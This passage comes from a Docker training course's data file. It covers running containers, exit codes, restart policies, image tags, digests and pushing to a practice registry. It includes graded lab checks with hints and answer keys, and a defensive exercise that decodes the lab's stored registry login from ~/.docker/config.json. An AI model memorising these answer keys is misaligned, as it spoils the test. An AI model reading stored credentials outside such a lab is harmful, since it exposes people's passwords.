<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>-d</code></td>
<td><strong>Detached</strong>: in the background. docker prints the ID of the container</td>
</tr>
<tr>
<td><code>--name web</code></td>
<td>A name of your own. Without it, docker invents one, like <code>brave_turing</code></td>
</tr>
<tr>
<td><code>-p 8080:80</code></td>
<td><strong>Publish</strong> a port: port 8080 of the host leads to port 80 of the container. Outside first, inside second</td>
</tr>
<tr>
<td><code>-e KEY=VALUE</code></td>
<td>An <strong>environment variable</strong>. Most images are configured this way</td>
</tr>
<tr>
<td><code>nginx:1.27-alpine</code></td>
<td>The image. Everything after it would be the command for the container</td>
</tr>
</tbody></table></div>
<p>The options stand <strong>before</strong> the image. <code>docker run nginx -d</code> would give the <code>-d</code> to nginx.</p>
<p>Two containers cannot have the same name, and two cannot publish the same port of the host:</p>
<pre><code>Error response from daemon: Conflict. The container name &quot;/web&quot; is already in use by container &quot;5d1e...&quot;.
... Bind for 0.0.0.0:8080 failed: port is already allocated
</code></pre>
<h2 id="s-look-at-it">Look at it</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Shows</th>
</tr>
</thead>
<tbody><tr>
<td><code>docker ps</code>, <code>docker ps -a</code></td>
<td>Running containers, all containers</td>
</tr>
<tr>
<td><code>docker logs web</code>, <code>docker logs -f --tail 20 web</code></td>
<td>What it has written. <code>-f</code> keeps following, Ctrl+C ends it</td>
</tr>
<tr>
<td><code>docker exec web id</code></td>
<td>The output of one more command inside</td>
</tr>
<tr>
<td><code>docker exec -it web sh</code></td>
<td>A shell inside. Small images have <code>sh</code>, but no <code>bash</code></td>
</tr>
<tr>
<td><code>docker inspect web</code></td>
<td>All settings and the state, as JSON</td>
</tr>
<tr>
<td><code>docker stats --no-stream</code></td>
<td>Processor and memory of all containers</td>
</tr>
<tr>
<td><code>docker port web</code></td>
<td>Published ports</td>
</tr>
</tbody></table></div>
<p>Programs in containers should write their log to the screen, not to a file. docker collects it.</p>
<h2 id="s-replace-do-not-repair">Replace, do not repair</h2>
<p>Variables, ports and volumes are fixed when the container is made. To change them, you make a new one:</p>
<pre><code>docker rm -f web
docker run -d --name web -p 8080:80 -e NAME=value nginx:1.27-alpine
</code></pre>
<p>That feels wrong at first. But when a container can be replaced at any time, updates and repairs are easy. Do not install or change things in a running container: the next one will not have them.</p>
<p>Only a few settings can be changed in place, with <code>docker update</code>: memory, processor time, and the restart policy.</p>
<h2 id="s-exit-codes">Exit codes</h2>
<p>A container ends when its first process ends. The code says how.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Code</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td>0</td>
<td>Finished without a problem</td>
</tr>
<tr>
<td>1, 2, ...</td>
<td>The program reports an error. Read <code>docker logs</code></td>
</tr>
<tr>
<td>125</td>
<td>docker itself could not do it, for example because of a wrong option</td>
</tr>
<tr>
<td>126</td>
<td>The program was found, but could not be started</td>
</tr>
<tr>
<td>127</td>
<td>The program was not found</td>
</tr>
<tr>
<td>137</td>
<td>Killed with SIGKILL (128 + 9): out of memory, or <code>docker stop</code> lost its patience</td>
</tr>
<tr>
<td>143</td>
<td>Ended by SIGTERM (128 + 15)</td>
</tr>
</tbody></table></div>
<p><code>docker stop</code> first sends SIGTERM, the polite request. If the process is still there after 10 seconds, it sends SIGKILL. Process number 1 has a special right in Linux: it ignores signals that it has not prepared for. That is why a plain <code>sleep</code> or a shell script as first process always needs the full 10 seconds.</p>
<h2 id="s-restart-policies-and-limits">Restart policies and limits</h2>
<div class="md-t"><table>
<thead>
<tr>
<th><code>--restart</code></th>
<th>Starts again</th>
</tr>
</thead>
<tbody><tr>
<td><code>no</code></td>
<td>Never. This is the default</td>
</tr>
<tr>
<td><code>on-failure:5</code></td>
<td>After an error, at most 5 times</td>
</tr>
<tr>
<td><code>always</code></td>
<td>Always, also after a reboot</td>
</tr>
<tr>
<td><code>unless-stopped</code></td>
<td>Always, but not if you stopped it yourself</td>
</tr>
</tbody></table></div>
<p>A policy does not repair anything. A program that crashes at the start will crash again and again. <code>docker ps</code> then shows <code>Restarting (2) 5 seconds ago</code>. This is called a <strong>crash loop</strong>, and the answer is in the logs.</p>
<pre><code>docker update --restart unless-stopped web
docker update --memory 128m --memory-swap 128m web
</code></pre>
<p><code>--memory-swap</code> is the limit for memory and <strong>swap</strong> together. Swap is space on the disk that is used when the memory is full. With the same number for both, the container gets no swap.</p>
<h2 id="s-clean-up">Clean up</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Removes</th>
</tr>
</thead>
<tbody><tr>
<td><code>docker rm web</code></td>
<td>One stopped container</td>
</tr>
<tr>
<td><code>docker rm -f web</code></td>
<td>One container, even if it runs</td>
</tr>
<tr>
<td><code>docker container prune</code></td>
<td>All stopped containers</td>
</tr>
<tr>
<td><code>docker run --rm ...</code></td>
<td>The container removes itself at the end</td>
</tr>
<tr>
<td><code>docker system prune</code></td>
<td>Stopped containers, unused networks, nameless images, build cache</td>
</tr>
</tbody></table></div>
<p><code>--rm</code> is perfect for tools: <code>docker run --rm python:3.12-slim python --version</code> uses Python without installing it.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://docs.docker.com/reference/cli/docker/container/run/" target="_blank" rel="noopener noreferrer">docker run, reference</a></li>
<li><a href="https://docs.docker.com/engine/containers/start-containers-automatically/" target="_blank" rel="noopener noreferrer">Start containers automatically</a></li>
<li><a href="https://docs.docker.com/engine/containers/resource_constraints/" target="_blank" rel="noopener noreferrer">Resource constraints</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"wozniak",title:"Steve Wozniak is not boring",story:"A container without a name gets one from Docker: an adjective and a scientist, like brave_turing. One pair can never appear. The source code says: if the name is boring_wozniak, try again, because Steve Wozniak is not boring.",clue:"Give a container the one name that Docker itself refuses to give.",when:"box(boring_wozniak) || tried(/boring_wozniak/)",link:["Read the source code","https://github.com/moby/moby/blob/v28.0.0/pkg/namesgenerator/names-generator.go"],clueHtml:"Give a container the one name that Docker itself refuses to give."},{id:"moby",title:"The whale has a name",story:"Docker's whale is called Moby Dock. The logo came out of a design contest in 2013, where people voted for the whale with containers on its back. The open source project behind Docker is called Moby to this day.",clue:"Ask for the big white whale: `docker run moby`, or give a container that name.",when:"tried(/\\bmoby\\b/i)",link:["The Moby Project","https://mobyproject.org/"],clueHtml:"Ask for the big white whale: <code>docker run moby</code>, or give a container that name."},{id:"zombie",title:"Who buries the dead?",story:"When a process ends, its parent must collect the exit code. If nobody does, a zombie stays in the list. On a normal system process 1 cleans up after orphans. In a container, process 1 is your program, and it never learned that. For this, docker has the option `--init`.",clue:"Give a container a proper process 1: use the option `--init`.",when:"typed(/docker (container )?(run|create) .*--init\\b/)",link:["Tini, the smallest init","https://github.com/krallin/tini"],clueHtml:"Give a container a proper process 1: use the option <code>--init</code>."}]},{schema_version:1,id:"06-images",title:"Images, tags and registries",summary:"Names, layers and fingerprints. Fetch the right version, publish an image of your own, and learn why latest is a trap.",track:"core",difficulty:"beginner",estimated_minutes:40,tags:["docker","images","tags","registry","digest"],objectives:["Read the full name of an image","Compare images by size and layers","Publish an image in a registry","Pin a version by its digest","Clean up unused images"],standards:{nist:["SP 800-190"],mitre_attack:["T1525","T1552.001"],cis:["Control 2"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["containers"],world:{admin:!0},apps:["terminal","boxview","files","guide"],open:["terminal"],banner:!1,notify:{title:"One image for all harbours",body:"From ops: the berth board is a small web page. Please pack it into an image and put it into our registry, registry.harbourline.lab. Your login there is learner, with your usual password shellschool.",icon:"report"},files:[{path:"/home/learner/site/index.html",content:`<h1>Berth board</h1>
<p>Aurora at berth 4, Nordlys at berth 2.</p>
`,age:1}],docker:{images:["alpine:3.12","alpine:3.20"],run:["docker run -d --name old-proxy nginx:1.16"],ago:40}},checks:[{id:"pull",title:"Fetch the image `nginx` in the version `1.27-alpine`, without starting a container",type:"simulated_state",condition:"image(nginx:1.27-alpine)",see:{t:"Fetch and look",id:"s-fetch-and-look"},near:[{k:"if",cond:"image(nginx:latest) && !image(nginx:1.27-alpine)",html:"Without a tag you get <code>latest</code>. Write the tag after a colon."}],hints:["The command is <code>docker pull</code>.","The name, a colon, the tag.","<code>docker pull nginx:1.27-alpine</code>"],learnHtml:"Until now, <code>docker run</code> has fetched images on the way. You can also fetch one first, for example before you travel. The part after the colon is the <strong>tag</strong>. <code>1.27-alpine</code> means: version 1.27, built on the small Alpine Linux.",answer:{cmds:["docker pull nginx:1.27-alpine"]},titleHtml:"Fetch the image <code>nginx</code> in the version <code>1.27-alpine</code>, without starting a container"},{id:"size",title:"Fetch `nginx:1.27` as well, and compare. What does `docker images` show as DISK USAGE for `nginx:1.27`?",type:"answer_submitted",prompt:"Size",accept:["257mb","257 mb","257"],see:{t:"Fetch and look",id:"s-fetch-and-look"},near:[{k:"ans",v:"65.5MB",html:"That is nginx:1.27-alpine. Look at the other line."},{k:"ans",v:"69.5MB",html:"That is the size of the download. Take DISK USAGE."}],hints:["Fetch it with <code>docker pull nginx:1.27</code>, then list all images.","<code>docker images nginx</code>, column DISK USAGE.","It is <strong>257MB</strong>, four times as much as the one with Alpine."],learnHtml:"The same program exists on different foundations. <code>nginx:1.27</code> stands on Debian, the other one on Alpine. A smaller image is fetched faster, and contains fewer programs that could have holes.",answer:{v:"257mb"},titleHtml:"Fetch <code>nginx:1.27</code> as well, and compare. What does <code>docker images</code> show as DISK USAGE for <code>nginx:1.27</code>?"},{id:"history",title:"Look at the history of `nginx:1.27-alpine`. Which version number does the line with `ENV` set?",type:"answer_submitted",prompt:"Version",accept:["1.27.2","nginx_version=1.27.2"],see:{t:"Layers",id:"s-layers"},near:[{k:"ans",v:"1.27",html:"The tag says 1.27. Inside, the version is more exact."}],hints:["The command has the name history.","<code>docker history nginx:1.27-alpine</code>. ENV sets a variable.","<code>ENV NGINX_VERSION=</code><strong>1.27.2</strong>"],learnHtml:"An image is a stack of building steps, and it carries its own history along. You can read how it was made, without the original recipe.",answer:{v:"1.27.2"},titleHtml:"Look at the history of <code>nginx:1.27-alpine</code>. Which version number does the line with <code>ENV</code> set?"},{id:"latest",title:"Our registry has `berth-api` in the versions 1.4, 1.5 and 1.6. Which version do you get with `latest`?",detail:"Run `registry.harbourline.lab/berth-api:latest` with the command `berth-api --version`.",type:"answer_submitted",prompt:"Version",accept:["1.4","berth-api 1.4"],see:{t:"Latest is only a name",id:"s-latest-is-only-a-name"},near:[{k:"ans",v:"1.6",html:"That would be the newest. Run it, and see what you really get."}],hints:["Add <code>--rm</code>, so that nothing is left over.","<code>docker run --rm registry.harbourline.lab/berth-api:latest berth-api --version</code>","It is <strong>1.4</strong>. Nobody has moved the label since 1.5 and 1.6 came out. In this case, that was lucky: 1.6 is broken."],learnHtml:"Many people believe that <code>latest</code> is the newest version. Try it with our own registry. The program can tell you its version itself.",answer:{v:"1.4"},titleHtml:"Our registry has <code>berth-api</code> in the versions 1.4, 1.5 and 1.6. Which version do you get with <code>latest</code>?",detailHtml:"Run <code>registry.harbourline.lab/berth-api:latest</code> with the command <code>berth-api --version</code>."},{id:"digest",title:"Every image has a fingerprint. Which are the first six characters after `sha256:` in the digest of `nginx:1.27-alpine`?",type:"answer_submitted",prompt:"Six characters",accept:["a1f808","sha256:a1f808","/^(sha256:)?a1f808[0-9a-f]*$/"],see:{t:"Latest is only a name",id:"s-latest-is-only-a-name"},near:[{k:"ans",v:"8397a0",html:"That is nginx:1.27. The question is about nginx:1.27-alpine."}],hints:["<code>docker pull</code> prints the digest at the end. <code>docker images</code> has an option to show it.","<code>docker images --digests</code>","It begins with <strong>a1f808</strong>. In Docker 29, the ID in <code>docker images</code> is the beginning of the same number."],learnHtml:"A tag can be moved, a <strong>digest</strong> cannot. It is computed from the content. With <code>nginx@sha256:...</code> you always get exactly the same bytes, or an error.",answer:{v:"a1f808"},titleHtml:"Every image has a fingerprint. Which are the first six characters after <code>sha256:</code> in the digest of <code>nginx:1.27-alpine</code>?"},{id:"commit",title:"Copy `~/site/index.html` into a running `nginx:1.27-alpine` container, and turn the container into the image `board:1.0`",type:"simulated_state",condition:"image(board:1.0) && inimgLike(board:1.0, /usr/share/nginx/html/index.html, /Berth board/)",see:{t:"From container to image",id:"s-from-container-to-image"},near:[{k:"if",cond:"image(board:1.0) && inimgLike(board:1.0, /usr/share/nginx/html/index.html, /Welcome to nginx/)",html:"The image still has the old page. Copy the file first, then commit again."},{k:"if",cond:"image(board:latest) && noimage(board:1.0)",html:"Your image is called board:latest now. Add the tag: <code>docker tag board board:1.0</code>."}],hints:["Three steps: <code>docker run -d</code>, <code>docker cp</code>, <code>docker commit</code>.","<code>docker cp ~/site/index.html NAME:/usr/share/nginx/html/</code>. After that, <code>docker commit NAME board:1.0</code>.","<code>docker run -d --name tmp nginx:1.27-alpine</code>, <code>docker cp ~/site/index.html tmp:/usr/share/nginx/html/</code>, <code>docker commit tmp board:1.0</code>"],learnHtml:"Take the shortest way to an image of your own: start a container, change it, and freeze it. <code>docker cp</code> copies files between your computer and a container. nginx shows the files in <code>/usr/share/nginx/html</code>.",answer:{cmds:["docker run -d --name tmp nginx:1.27-alpine","docker cp ~/site/index.html tmp:/usr/share/nginx/html/","docker commit tmp board:1.0"]},titleHtml:"Copy <code>~/site/index.html</code> into a running <code>nginx:1.27-alpine</code> container, and turn the container into the image <code>board:1.0</code>"},{id:"tag",title:"Give `board:1.0` a second name for our registry: `registry.harbourline.lab/board:1.0`",type:"simulated_state",condition:"image(registry.harbourline.lab/board:1.0) && inimgLike(registry.harbourline.lab/board:1.0, /usr/share/nginx/html/index.html, /Berth board/)",see:{t:"The name of an image",id:"s-the-name-of-an-image"},near:[],hints:["First the name that exists, then the new one.","The new name has three parts: registry, name, tag.","<code>docker tag board:1.0 registry.harbourline.lab/board:1.0</code>"],learnHtml:"The name decides where an image belongs. For another registry, it needs the address of the registry in front. <code>docker tag</code> adds a name, and copies nothing.",answer:{cmds:["docker tag board:1.0 registry.harbourline.lab/board:1.0"]},titleHtml:"Give <code>board:1.0</code> a second name for our registry: <code>registry.harbourline.lab/board:1.0</code>"},{id:"push",title:"Log in to the registry, and upload the image",type:"simulated_state",condition:"pushed(registry.harbourline.lab/board:1.0)",see:{t:"Publish an image",id:"s-publish-an-image"},near:[{k:"cmd",re:"^docker push board",fl:"",html:"This name has no registry in it, so docker wants to send it to Docker Hub. Use the full name."},{k:"cmd",re:"^docker login *$",fl:"",html:"Without an address, this logs you in to Docker Hub. Add <code>registry.harbourline.lab</code>."},{k:"prog",name:"docker"}],hints:["Two commands: login with the address of the registry, then push with the full name.","<code>docker login registry.harbourline.lab</code>, and answer the questions.","<code>docker login registry.harbourline.lab -u learner</code>, then <code>docker push registry.harbourline.lab/board:1.0</code>"],learnHtml:"Now upload it. The registry wants to know who you are. Your user is learner, your password is shellschool. docker sends only the layers that the registry does not have yet.",answer:{cmds:["docker login registry.harbourline.lab -u learner","docker push registry.harbourline.lab/board:1.0"]},titleHtml:"Log in to the registry, and upload the image"},{id:"creds",title:"docker has warned you. Look into `~/.docker/config.json`. What do you get when you decode the value of `auth`?",type:"answer_submitted",prompt:"Decoded text",accept:["learner:shellschool"],see:{t:"Publish an image",id:"s-publish-an-image"},near:[{k:"ans",v:"shellschool",html:"That is the password. The decoded text has the user name in front, with a colon."}],hints:["<code>cat ~/.docker/config.json</code>, and copy the value behind auth.","<code>echo VALUE | base64 -d</code> decodes it.","It says <strong>learner:shellschool</strong>. Whoever reads this file has your password."],learnHtml:"docker has stored your login, and warned you about it. Is it encrypted? The value looks strange, but it is only base64, a way to write bytes with letters.",answer:{v:"learner:shellschool"},titleHtml:"docker has warned you. Look into <code>~/.docker/config.json</code>. What do you get when you decode the value of <code>auth</code>?"},{id:"logout",title:"Take the password away again: log out from the registry",type:"simulated_state",condition:'pushed(registry.harbourline.lab/board:1.0) && has(/home/learner/.docker/config.json, /^(?![\\s\\S]*"auth":)/)',see:{t:"Publish an image",id:"s-publish-an-image"},near:[{k:"cmd",re:"^docker logout *$",fl:"",html:"This logs you out from Docker Hub only. Add the address of our registry."},{k:"cmd",re:"^rm .*config\\.json",fl:"",html:"That removes the password, and all other settings with it. Better: <code>docker logout registry.harbourline.lab</code>."}],hints:["There is a command for the way back.","It needs the same address as the login.","<code>docker logout registry.harbourline.lab</code>"],learnHtml:"Attackers look for this file first, because it opens the door to all images of a company. On a computer that others use, do not leave it there.",answer:{cmds:["docker logout registry.harbourline.lab"]},titleHtml:"Take the password away again: log out from the registry"},{id:"save",title:"The harbour office has no internet. Write `board:1.0` into the file `~/board.tar`",type:"simulated_state",condition:"exists(/home/learner/board.tar) && saved == board:1.0 || exists(/home/learner/board.tar) && saved == registry.harbourline.lab/board:1.0",see:{t:"Publish an image",id:"s-publish-an-image"},near:[{k:"cmd",re:"^docker export",fl:"",html:"<code>export</code> writes the files of a container, without history and settings. For an image, use <code>docker save</code>."}],hints:["The command is <code>docker save</code>. It needs to know the file.","The option for the file is <code>-o</code>.","<code>docker save -o ~/board.tar board:1.0</code>"],learnHtml:"Not every computer reaches a registry. An image can also travel as a file, on a USB stick for example. The archive contains all layers, with everything that is in them.",answer:{cmds:["docker save -o ~/board.tar board:1.0"]},titleHtml:"The harbour office has no internet. Write <code>board:1.0</code> into the file <code>~/board.tar</code>"},{id:"rmi",title:"Try to remove the image `nginx:1.16`. Which container is still using it?",type:"answer_submitted",prompt:"Name of the container",accept:["old-proxy"],see:{t:"Clean up",id:"s-clean-up"},near:[],hints:["<code>docker rmi nginx:1.16</code> shows an ID. <code>docker ps -a</code> shows which name belongs to it.","Look for nginx:1.16 in the column IMAGE.","The container is called <strong>old-proxy</strong>."],learnHtml:"<code>nginx:1.16</code> is from 2019. Before you delete something, docker checks whether a container still needs it, and refuses if so.",answer:{v:"old-proxy"},titleHtml:"Try to remove the image <code>nginx:1.16</code>. Which container is still using it?"},{id:"prune",title:"Remove `old-proxy`, and then the images `nginx:1.16` and `alpine:3.12`. They are years old",type:"simulated_state",condition:"nobox(old-proxy) && noimage(nginx:1.16) && noimage(alpine:3.12)",see:{t:"Clean up",id:"s-clean-up"},near:[{k:"if",cond:"nobox(old-proxy) && image(nginx:1.16)",html:"The container is gone, so the image can go now, too: <code>docker rmi nginx:1.16</code>."}],hints:["The container is running, so removing it needs force.","Then <code>docker rmi</code> with both images.","<code>docker rm -f old-proxy</code>, <code>docker rmi nginx:1.16 alpine:3.12</code>"],learnHtml:"Now in the right order: first the container, then the images. If you use <code>docker image prune -a</code>, all images without a container are gone, also the ones that you wanted to keep.",answer:{cmds:["docker rm -f old-proxy","docker rmi nginx:1.16 alpine:3.12"]},titleHtml:"Remove <code>old-proxy</code>, and then the images <code>nginx:1.16</code> and <code>alpine:3.12</code>. They are years old"}],flags:[],quiz:[{id:"q1",prompt:"What does the tag `latest` mean?",options:["The image was updated today","A version that still gets security updates","The name you get without a tag","The newest version that exists"],correct:2,explanation:"It is an ordinary name. Somebody has to move it by hand, and nobody guarantees that they do.",promptHtml:"What does the tag <code>latest</code> mean?",optionsHtml:["The image was updated today","A version that still gets security updates","The name you get without a tag","The newest version that exists"],explHtml:"It is an ordinary name. Somebody has to move it by hand, and nobody guarantees that they do."},{id:"q2",prompt:"You want to be sure to run exactly the image that you have tested. What do you use?",options:["The digest, name@sha256:...","The version, for example 1.27","The name of the maintainer","latest"],correct:0,explanation:"A tag can point to another image tomorrow. The digest is computed from the content, so it always means the same bytes.",promptHtml:"You want to be sure to run exactly the image that you have tested. What do you use?",optionsHtml:["The digest, name@sha256:...","The version, for example 1.27","The name of the maintainer","latest"],explHtml:"A tag can point to another image tomorrow. The digest is computed from the content, so it always means the same bytes."},{id:"q3",prompt:"Ten images are built on `alpine:3.20`. How often is Alpine stored on the disk?",options:["Once","Never, it is only a link","Twice","Ten times"],correct:0,explanation:"Layers are shared. The same is true for downloading: a layer that is here already is not fetched again.",promptHtml:"Ten images are built on <code>alpine:3.20</code>. How often is Alpine stored on the disk?",optionsHtml:["Once","Never, it is only a link","Twice","Ten times"],explHtml:"Layers are shared. The same is true for downloading: a layer that is here already is not fetched again."},{id:"q4",prompt:"Why is `docker commit` a bad way to make images for daily use?",options:["It is much slower than `docker build`","Nobody can see or repeat how it was made","The image cannot be pushed to a registry","It deletes the container that you work in"],correct:1,explanation:"A Dockerfile is a recipe that you can read, check and repeat. That is the next lab.",promptHtml:"Why is <code>docker commit</code> a bad way to make images for daily use?",optionsHtml:["It is much slower than <code>docker build</code>","Nobody can see or repeat how it was made","The image cannot be pushed to a registry","It deletes the container that you work in"],explHtml:"A Dockerfile is a recipe that you can read, check and repeat. That is the next lab."},{id:"q5",prompt:"What protects the password in `~/.docker/config.json`?",options:["A hash, as in `/etc/shadow`","The registry, which checks your address","Only the file permissions","Strong encryption with your login password"],correct:2,explanation:"Everybody who can read the file can decode it. Use a credential helper, a token with few rights, or log out.",promptHtml:"What protects the password in <code>~/.docker/config.json</code>?",optionsHtml:["A hash, as in <code>/etc/shadow</code>","The registry, which checks your address","Only the file permissions","Strong encryption with your login password"],explHtml:"Everybody who can read the file can decode it. Use a credential helper, a token with few rights, or log out."}],groups:[{title:"Choose an image",checks:["pull","size","history","latest","digest"]},{title:"Your own image",checks:["commit","tag","push"]},{title:"What docker remembers",checks:["creds","logout","save"]},{title:"Clean up",checks:["rmi","prune"]}],walk:`<ol>
<li><code>docker pull nginx:1.27-alpine</code></li>
<li><code>docker pull nginx:1.27</code>, <code>docker images</code>: 257MB against 65.5MB</li>
<li><code>docker history nginx:1.27-alpine</code>: 1.27.2</li>
<li><code>docker run --rm registry.harbourline.lab/berth-api:latest berth-api --version</code>: 1.4</li>
<li><code>docker images --digests</code>: a1f808...</li>
<li><code>docker run -d --name tmp nginx:1.27-alpine</code>, <code>docker cp site/index.html tmp:/usr/share/nginx/html/</code>, <code>docker commit tmp board:1.0</code></li>
<li><code>docker tag board:1.0 registry.harbourline.lab/board:1.0</code></li>
<li><code>docker login registry.harbourline.lab</code>, <code>docker push registry.harbourline.lab/board:1.0</code></li>
<li><code>cat ~/.docker/config.json</code>, then <code>echo ... | base64 -d</code></li>
<li><code>docker logout registry.harbourline.lab</code></li>
<li><code>docker save -o ~/board.tar board:1.0</code></li>
<li><code>docker rmi nginx:1.16</code>, <code>docker ps -a</code>: old-proxy</li>
<li><code>docker rm -f old-proxy</code>, <code>docker rmi nginx:1.16 alpine:3.12</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to read the full name of an image</li>
<li>What layers, tags and digests are</li>
<li>How to publish an image in a registry</li>
<li>How to keep passwords and old images from piling up</li>
</ul>
<h2 id="s-the-name-of-an-image">The name of an image</h2>
<pre><code>registry.harbourline.lab/board:1.0
\\______________________/ \\___/ \\_/
        registry          name  tag
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>If you leave it out</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Registry</strong>: the server that stores images</td>
<td><code>docker.io</code>, Docker Hub</td>
</tr>
<tr>
<td><strong>Name</strong>, also called repository</td>
<td>-</td>
</tr>
<tr>
<td><strong>Tag</strong>: the version or variant</td>
<td><code>latest</code></td>
</tr>
</tbody></table></div>
<p>So <code>nginx</code> is short for <code>docker.io/library/nginx:latest</code>. <code>library</code> stands for the official images, which are checked by Docker. All other images on Docker Hub have a user name in front, like <code>somebody/nginx</code>. Everybody can publish there. Look at who made an image before you run it.</p>
<p>Common endings of tags: <code>-alpine</code> is built on Alpine Linux and small, <code>-slim</code> is a reduced Debian.</p>
<h2 id="s-fetch-and-look">Fetch and look</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>docker pull nginx:1.27-alpine</code></td>
<td>Fetches an image, without starting it</td>
</tr>
<tr>
<td><code>docker images</code>, <code>docker images nginx</code></td>
<td>Lists the images that are here</td>
</tr>
<tr>
<td><code>docker history IMAGE</code></td>
<td>Shows the steps from which the image was built</td>
</tr>
<tr>
<td><code>docker inspect IMAGE</code></td>
<td>Everything as JSON</td>
</tr>
<tr>
<td><code>docker search redis</code></td>
<td>Searches on Docker Hub</td>
</tr>
</tbody></table></div>
<p>The practice registry of these labs has copies of alpine, busybox, debian, golang, hello-world, nginx, postgres, python, redis and ubuntu, in a few versions. The real Docker Hub has millions of images.</p>
<p><code>docker images</code> in Docker 29 shows two sizes. CONTENT SIZE is the packed download, DISK USAGE is packed and unpacked together. The letter U means that a container uses the image. Older versions show one SIZE and an own column for the tag.</p>
<h2 id="s-layers">Layers</h2>
<p>Every building step that changes files makes a <strong>layer</strong>. Images on the same base share its layers. That saves space on the disk and time in the network: <code>docker pull</code> says <code>Already exists</code> for layers that are here.</p>
<p>In the window Container Map, tab Images, you can click on a layer and see its files. Shared layers are grey.</p>
<h2 id="s-latest-is-only-a-name">Latest is only a name</h2>
<p>A <strong>tag</strong> is a label that somebody sticks to an image. It can be moved to another image at any time. <code>latest</code> is not special at all: it is what you get when you write no tag. Nobody promises that it is the newest version.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>You write</th>
<th>You get</th>
</tr>
</thead>
<tbody><tr>
<td><code>nginx</code></td>
<td>Whatever is called latest today</td>
</tr>
<tr>
<td><code>nginx:1.27</code></td>
<td>Version 1.27 with some repairs. Can change</td>
</tr>
<tr>
<td><code>nginx:1.27.2</code></td>
<td>This version. Rarely changes</td>
</tr>
<tr>
<td><code>nginx@sha256:a1f8...</code></td>
<td>Exactly these bytes, for ever</td>
</tr>
</tbody></table></div>
<p>The <strong>digest</strong> is a fingerprint of the content, made with SHA-256. If one bit changes, the digest changes. For important systems, people pin the digest, so that nobody can exchange the image behind their back. Then they must also remember to update it.</p>
<h2 id="s-publish-an-image">Publish an image</h2>
<pre><code>docker tag board:1.0 registry.harbourline.lab/board:1.0
docker login registry.harbourline.lab
docker push registry.harbourline.lab/board:1.0
docker logout registry.harbourline.lab
</code></pre>
<p><code>docker tag</code> does not copy anything. It gives the same image one more name. The name decides to which registry <code>push</code> sends it.</p>
<p>After <code>login</code>, docker stores your password in <code>~/.docker/config.json</code>, only in <strong>base64</strong>. That is a way to write bytes as letters, not encryption: <code>base64 -d</code> turns it back. Attackers know this file, and search for it on every computer that they get into. Better:</p>
<ul>
<li>Use a <strong>credential helper</strong>, which stores passwords in the key store of the system</li>
<li>Use an access token with few rights instead of your real password</li>
<li><code>docker logout</code> on computers that others use</li>
<li>In scripts: <code>docker login --password-stdin</code>, never <code>-p</code>, because options are visible in the history and in the list of processes</li>
</ul>
<p>Without a registry, <code>docker save -o board.tar board:1.0</code> writes an image into a file, and <code>docker load -i board.tar</code> reads it on another computer.</p>
<h2 id="s-from-container-to-image">From container to image</h2>
<p><code>docker cp FILE CONTAINER:PATH</code> copies a file into a container. <code>docker commit CONTAINER IMAGE</code> turns a container with its changes into an image. It is good for a quick experiment, and for keeping evidence after an attack. For daily work, use a Dockerfile, because it can be read and repeated.</p>
<h2 id="s-clean-up">Clean up</h2>
<p>An image cannot be removed while a container needs it, even a stopped one.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Removes</th>
</tr>
</thead>
<tbody><tr>
<td><code>docker rmi nginx:1.16</code></td>
<td>One image, or only one of its names</td>
</tr>
<tr>
<td><code>docker image prune</code></td>
<td>Images without a name</td>
</tr>
<tr>
<td><code>docker image prune -a</code></td>
<td>All images that no container uses</td>
</tr>
<tr>
<td><code>docker system df</code></td>
<td>Nothing. It shows what takes the space</td>
</tr>
</tbody></table></div>
<p>Old images are not only a waste of space. They contain old software with known holes, and somebody may start them by accident. Lab 11 looks for these holes.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://docs.docker.com/reference/cli/docker/image/tag/" target="_blank" rel="noopener noreferrer">docker image tag, reference</a></li>
<li><a href="https://docs.docker.com/reference/cli/docker/login/" target="_blank" rel="noopener noreferrer">docker login and credential stores</a></li>
<li><a href="https://github.com/opencontainers/image-spec" target="_blank" rel="noopener noreferrer">OCI image specification</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"cryptohub",title:"Free images, with a miner inside",story:"In 2017 and 2018, an account called docker123321 published 17 images on Docker Hub, named like Tomcat or MySQL. They were pulled more than 5 million times. Inside, a hidden program mined Monero coins for the attackers, worth about 90,000 dollars.",clue:"Search on Docker Hub for a `tomcat` or `mysql`, or try to pull one.",when:"typed(/docker search .*(tomcat|mysql|cron)/i) || tried(/docker (pull|run) .*(docker123321|tomcat|mysql)/)",link:["The report from 2018","https://arstechnica.com/information-technology/2018/06/backdoored-images-downloaded-5-million-times-finally-removed-from-docker-hub/"],clueHtml:"Search on Docker Hub for a <code>tomcat</code> or <code>mysql</code>, or try to pull one."},{id:"scratch",title:"Built on nothing",story:"The smallest base image is called `scratch`, and it contains nothing at all: no shell, no files, zero bytes. You cannot pull it. You can only build on it. The image hello-world does that. It is a single small program, alone in an empty world.",clue:"Try to pull the image that is nothing: `scratch`.",when:"tried(/docker (pull|run|image pull) .*\\bscratch\\b/)",link:["scratch on Docker Hub","https://hub.docker.com/_/scratch"],clueHtml:"Try to pull the image that is nothing: <code>scratch</code>."},{id:"birthday",title:"More images than atoms",story:"A digest has 256 bits. That makes about 10 to the power of 77 possible fingerprints, close to the number of atoms in the visible universe. Nobody has ever found two different files with the same SHA-256. For its older brother SHA-1, it happened in 2017.",clue:"Write a whole digest by hand: show images without shortening their IDs.",when:"typed(/docker (images|image ls|ps|inspect).*--no-trunc/)",link:["Hash functions, 